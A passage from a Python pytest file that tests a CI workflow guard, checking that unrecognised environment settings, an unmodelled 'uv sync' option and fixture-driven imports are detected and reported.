    assert imports is not None
    assert "tools.check_attack_tactic_vocabulary" in imports


@pytest.mark.parametrize(
    ("scope", "name", "value", "expected"),
    [
        ("step", "PYTEST_ADDOPTS", "-p tools.pytest_shard_plugin", "env PYTEST_ADDOPTS"),
        ("job", "RAES_PYTHON_COMPATIBILITY_SMOKE_ONLY", "0", "env RAES_PYTHON_COMPATIBILITY_SMOKE_ONLY=0"),
    ],
)
def test_the_trigger_guard_reports_an_unmodelled_setting(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, scope: str, name: str, value: str, expected: str
) -> None:
    workflow = yaml.safe_load(_BOOTSTRAP_QUALIFICATION.read_text(encoding="utf-8"))
    job = workflow["jobs"]["generic-tool-platforms"]
    target = next(step for step in job["steps"] if "pytest" in step.get("run", "")) if scope == "step" else job
    target.setdefault("env", {})[name] = value
    changed = tmp_path / "bootstrap-qualification.yml"
    changed.write_text(yaml.safe_dump(workflow), encoding="utf-8")
    monkeypatch.setattr(sys.modules[__name__], "_BOOTSTRAP_QUALIFICATION", changed)

    assert expected in _qualification_settings()


def test_the_trigger_guard_reports_an_unmodelled_sync_option() -> None:
    inputs = _qualification_entry_points(["uv sync --project implementations/tooling/python --all-extras"], {})

    assert inputs.unrecognized == ["uv sync --project implementations/tooling/python --all-extras"]


def test_the_selected_test_scan_follows_a_fixture_named_by_a_module_mark(tmp_path: Path) -> None:
    module = tmp_path / "test_module_mark_probe.py"
    module.write_text(
        "import pytest\n\n"
        'pytestmark = pytest.mark.usefixtures("helper_state")\n\n'
        "@pytest.fixture\n"
        "def helper_state():\n"
        "    from tools import check_attack_tactic_vocabulary\n\n"
        "def test_real_curl_probe():\n"
        "    pass\n",
        encoding="utf-8",
    )

    imports = _selected_test_imports(module, "test_real_curl_probe", _IMPORT_ROOTS)

    assert imports is not None
    assert "tools.check_attack_tactic_vocabulary" in imports
